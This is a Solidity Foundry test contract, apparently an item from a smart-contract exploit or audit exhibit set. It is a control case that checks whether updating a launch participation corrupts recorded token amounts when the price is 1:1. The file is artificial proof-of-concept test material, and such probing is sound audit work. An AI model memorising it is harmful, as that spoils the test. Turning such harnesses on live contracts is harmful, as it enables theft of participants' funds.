// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_175_L09_r4 is ExhibitHarness {
    bytes32 private constant USER_ID = bytes32(uint256(0xA11CE));
    bytes32 private constant PART_ID = bytes32(uint256(1));
    bytes32 private constant NEW_PART_ID = bytes32(uint256(2));

    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = user1;
        _attacker(attacker);
        _protocol(address(launch));
        _measureToken(address(currency));

        _setupLaunchGroup();
        _setPriceOne();

        uint256 initialAmount = 1000 * 10 ** launch.tokenDecimals();
        uint256 newAmount = 2000 * 10 ** launch.tokenDecimals();

        _participate(attacker, initialAmount);
        _update(attacker, newAmount);

        uint256 recorded = launch.getUserTokensByLaunchGroup(testLaunchGroupId, USER_ID);
        // Control: at 1:1 price, currency delta == token delta, so recorded should equal newAmount.
        // If the bug were present regardless of price, this would differ.
        assertEq(recorded, newAmount, "control: corruption at 1:1 price");
    }

    function _setPriceOne() private {
        uint256 price = 10 ** launch.tokenDecimals();
        vm.prank(manager);
        launch.setLaunchGroupCurrency(
            testLaunchGroupId,
            address(currency),
            CurrencyConfig({tokenPriceBps: price, isEnabled: true})
        );
    }

    function _participate(address user, uint256 amount) private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: PART_ID,
            userId: USER_ID,
            userAddress: user,
            tokenAmount: amount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user);
        currency.approve(address(launch), type(uint256).max);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _update(address user, uint256 newAmount) private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: PART_ID,
            newLaunchParticipationId: NEW_PART_ID,
            userId: USER_ID,
            userAddress: user,
            tokenAmount: newAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user);
        launch.updateParticipation(req, sig);
        vm.stopPrank();
    }
}
